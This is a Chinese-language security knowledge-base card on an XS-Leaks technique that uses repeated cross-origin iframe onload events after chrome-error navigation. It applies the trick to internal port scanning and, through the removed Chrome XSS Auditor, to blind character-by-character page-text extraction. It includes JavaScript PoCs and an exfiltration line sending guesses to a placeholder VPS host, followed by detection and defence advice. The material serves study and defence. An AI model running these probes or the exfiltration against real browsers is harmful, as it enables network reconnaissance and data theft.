---
id: web-generic-xs-leaks-iframe-onload-chrome-error-oracle
title: 跨域 iframe onload + chrome-error://chromewebdata 导航结果 oracle：端口/资源存活探测与 XSS Auditor 盲注页面文本
type: scenario
domain: web
path: web/generic/xs-leaks
technique: iframe-onload-chrome-error-navigation-oracle
tags:
- web
- xs-leaks
- iframe
- onload
- chrome-error
- port-scan
- xss-auditor
- exfiltration
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V932
  verified_at: '2026-11-17T23:02:01+08:00'
  notes: 已对照原文全文及7张图片核对：iframe onload 成败均触发、失败后 URL 变 chrome-error://chromewebdata、追加# 二次 onload 差分、计数器防无限 onload、XSS Auditor(<78) 命中拦截转错误页并拼接猜测串外带，payload 与原文一致；已标注 XSS Auditor 在 Chrome 78 移除的版本边界。dedup 仅 related（script onload 状态码等其它 oracle 卡），非同一条链；dup-scan 无涉及 pair。未实机复跑。
url: /docs/web/generic/xs-leaks/web-generic-xs-leaks-iframe-onload-chrome-error-oracle/
draft: false
kb_aliases:
- iframe onload 端口扫描
- chrome-error 侧信道
- XSS Auditor 侧信道
- 二次 onload oracle
---

## 一句话结论

跨域 iframe 的 `onload` 在加载成功与失败时都会触发，但加载失败后浏览器会把 frame 导航到 `chrome-error://chromewebdata/`，此时在 `onload` 里执行 `iframe.src = iframe.src + '#'` 会再次发起导航并触发第二次 `onload`，而加载成功时追加锚点只是同文档跳转不会二次触发；据此用“是否二次 onload”即可判断任意 URL/端口是否可达。配合已废弃的 Chrome XSS Auditor（请求 URL 含页面内联脚本副本时强制转为错误页），可把“页面文本是否匹配猜测串”转成同一 oracle，实现逐字符盲注并以 iframe.src 请求外带数据。

## 原理

- **onload 不区分成败**：向未监听端口/不可达地址发起 iframe 请求最终也以错误页结束并触发 `onload`，单纯监听一次 onload 无法区分成功与失败。
- **失败后 URL 变成 chrome-error://chromewebdata/**：错误页的文档 URL 是特殊的 `chrome-error://chromewebdata/`；对 frame 再次设置 `src = 当前 src + '#'` 时，成功场景是原 URL 的同文档锚点跳转（不触发新 onload），失败场景则相对 chrome-error 地址产生新导航并再次触发 onload——二次 onload 即“请求失败”。
- **计数器写法**：外层 onload 计数加一后把 `src` 追加 `#`，若计数 >1 说明发生了第二次加载（端口不存在）；仅在计数 <2 时追加 `#` 避免无限 onload。
- **XSS Auditor 扩展（历史）**：Chrome <78 的 XSS Auditor 在请求 URL 中出现与响应体内联脚本相同的片段时会阻止响应并显示错误页。若目标搜索接口命中时返回含固定内联脚本的页面、未命中时返回普通页面，则把该脚本片段放进 URL：命中 → XSS Auditor 拦截 → chrome-error → 二次 onload；未命中 → 正常加载 → 单次 onload。这样“文本是否命中”变成一个布尔值。
- **盲注与外带**：把 flag 猜测串拼进查询参数，命中即走错误页分支；在二次 onload 分支内设置 `iframe.src='http://attacker/?flag='+encodeURIComponent(guess)`，攻击者日志即可收到命中字符，逐位扩展前缀还原 flag。
- **版本边界**：XSS Auditor 已在 Chrome 78（2019 年）移除，Chrome 之后的版本该链不可用；`iframe.src` 是否反映 chrome-error 地址、错误页是否可再次导航也随浏览器版本变化，使用前需在目标浏览器实测。端口/资源探测部分依赖同样的错误页行为。

## 触发条件

- 攻击者能在受害者浏览器执行 JavaScript（XSS/恶意页面），并能创建跨域 iframe。
- 目标浏览器存在“错误页 URL 可在 frame 内被再次导航”的 chrome-error 行为（旧版 Chrome/Chromium 系）。
- 若用于盲注页面文本：目标 Chrome 仍带 XSS Auditor（<78），且存在“命中/未命中返回不同页面、命中页含可被 URL 复制的内联脚本”的搜索接口。
- 攻击者服务器可记录回连请求（外带通道）。

## 利用步骤

1. 端口扫描/资源探测：创建 iframe 指向目标 `http://host:port/`，onload 中计数并把 `src` 追加 `#`；计数 >1 判定端口不存在（或请求失败），单次触发判定存在。
2. 盲注准备：找到命中与未命中响应不同的搜索/查询接口，提取命中页中一段内联脚本原文，作为 URL 参数的一部分（URL 编码）。
3. 构造猜测 URL：`https://target/search?q=<已知前缀+候选字符>&<内联脚本片段>`，让 URL 在命中时包含与响应脚本相同的片段。
4. 用窄/隐藏 iframe 加载该 URL，按二次 onload 判断命中；命中则在 onload 内把猜测串拼进攻击者 URL 发起外带请求。
5. 逐位扩展前缀，重复爆破直至完整 flag；也可换用轮询/延时区分分支以减少并发误判。

## PoC

端口/资源探测（原文）：

```javascript
var iframe = document.createElement('iframe');
var url = "http://192.168.170.129:6666/";
iframe.onload = () => {
    iframe.onload = () => { console.log('端口不存在'); };
    iframe.src = iframe.src + "#";
};
iframe.src = url;
document.body.appendChild(iframe);
```

计数器写法（防无限 onload）：

```javascript
var iframe = document.createElement('iframe');
var count = 0;
iframe.onload = () => {
    count++;
    if (count > 1) console.log("端口不存在");
    if (count < 2) iframe.src = iframe.src + "#";
};
iframe.src = "http://192.168.170.129:6666/";
document.body.appendChild(iframe);
```

盲注外带（原文思路）：命中时二次 onload 分支执行

```javascript
iframe.onload = () => {};
iframe.src = 'http://YOUR_VPS:PORT/?flag=' + encodeURIComponent(flag + char);
```

## 变体与关联

- 变体：轮询 `iframe.onload` 次数、结合 `iframe.src` 是否保持原 URL、或改用 fetch/图片等其它资源类型构造类似的“成功/失败”差分。
- 关联：其它 XS-Leaks oracle 见 [[web-generic-xs-leaks-script-onload-status-code-oracle]]（script 状态码）、[[web-generic-xs-leaks-img-onload-onerror-login-detect]]（图片重定向）、[[web-generic-xs-leaks-window-length-frame-counting]]（帧计数）。
- 边界：XSS Auditor 已移除，该盲注链只在旧版 Chrome/CTF 专用浏览器成立；错误页导航行为可能随版本/内核（Chrome vs Chromium vs 其它）变化；跨域下无法读取 iframe 内容，只能依赖 onload 事件差分。

## 检测与防御

- 检测：页面出现大量创建跨域 iframe、反复把 `src` 拼接 `#`、onload 计数异常的脚本；短时间内对不同主机/端口的 iframe 探测请求。
- 防御：升级现代浏览器（XSS Auditor 已移除、错误页行为收紧）；CSP `frame-src` 白名单限制可嵌入的 iframe 目标；对敏感页面禁止被 iframe 嵌入（`X-Frame-Options: DENY` / `frame-ancestors`）。
- 加固：敏感数据不放在可被搜索/命中差异反射的页面；对搜索接口做统一响应，避免“命中/未命中”产生可区分差异；监控异常 iframe 探测行为。
